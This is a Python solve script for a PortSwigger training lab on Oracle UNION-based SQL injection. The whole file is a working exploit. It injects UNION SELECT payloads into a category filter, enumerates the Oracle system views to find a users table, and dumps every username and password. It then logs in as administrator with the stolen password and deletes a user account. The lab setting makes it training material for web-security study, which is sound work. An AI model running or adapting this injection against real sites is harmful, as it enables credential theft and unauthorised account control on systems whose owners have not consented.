#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection attack, listing the database contents on Oracle.

Enumerates Oracle system views (all_tables, all_tab_columns) via UNION attack
on the category filter to extract administrator credentials and delete carlos.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def union_query(lab_host: str, col1: str, col2: str, source: str, where: str = "") -> list[str]:
    where_clause = f" WHERE {where}" if where else ""
    payload = f"' UNION SELECT {col1},{col2} FROM {source}{where_clause}--"
    resp = requests.get(
        f"https://{lab_host}/filter",
        params={"category": payload},
        verify=False,
    )
    return re.findall(r'<th>([^<]+)</th>', resp.text)


def find_users_table(lab_host: str) -> str:
    tables = union_query(lab_host, "table_name", "NULL", "all_tables")
    for t in tables:
        if t.upper().startswith("USERS"):
            return t
    return None


def find_columns(lab_host: str, table_name: str) -> tuple[str, str]:
    cols = union_query(lab_host, "column_name", "NULL", "all_tab_columns", f"table_name='{table_name}'")
    username_col = next((c for c in cols if "USER" in c.upper() or "NAME" in c.upper()), None)
    password_col = next((c for c in cols if "PASS" in c.upper()), None)
    return username_col, password_col


def dump_credentials(lab_host: str, table: str, username_col: str, password_col: str) -> list[tuple]:
    rows = union_query(lab_host, username_col, password_col, table)
    return list(zip(rows[::2], rows[1::2])) if len(rows) >= 2 else []


def delete_carlos(lab_host: str, password: str) -> None:
    session = requests.Session()
    session.verify = False

    resp = session.get(f"https://{lab_host}/login")
    csrf = re.search(r'name="csrf" value="([^"]+)"', resp.text)
    csrf_token = csrf.group(1) if csrf else ""

    session.post(
        f"https://{lab_host}/login",
        data={"csrf": csrf_token, "username": "administrator", "password": password},
    )
    resp = session.get(f"https://{lab_host}/admin/delete?username=carlos")
    print("[+] Carlos deleted." if resp.status_code in (200, 302) else f"[-] {resp.status_code}")


def main():
    parser = argparse.ArgumentParser(
        description="Oracle UNION SQLi — enumerate tables/columns and delete carlos"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    print("[*] Finding users table...")
    table = find_users_table(args.lab_host)
    if not table:
        print("[-] Users table not found.")
        return
    print(f"[+] Table: {table}")

    print("[*] Finding username/password columns...")
    username_col, password_col = find_columns(args.lab_host, table)
    print(f"[+] Columns: {username_col}, {password_col}")

    print("[*] Dumping credentials...")
    creds = dump_credentials(args.lab_host, table, username_col, password_col)
    for user, pwd in creds:
        print(f"    {user}:{pwd}")

    admin_pass = next((pwd for user, pwd in creds if "admin" in user.lower()), None)
    if admin_pass:
        print(f"[+] Administrator password: {admin_pass}")
        delete_carlos(args.lab_host, admin_pass)


if __name__ == "__main__":
    main()
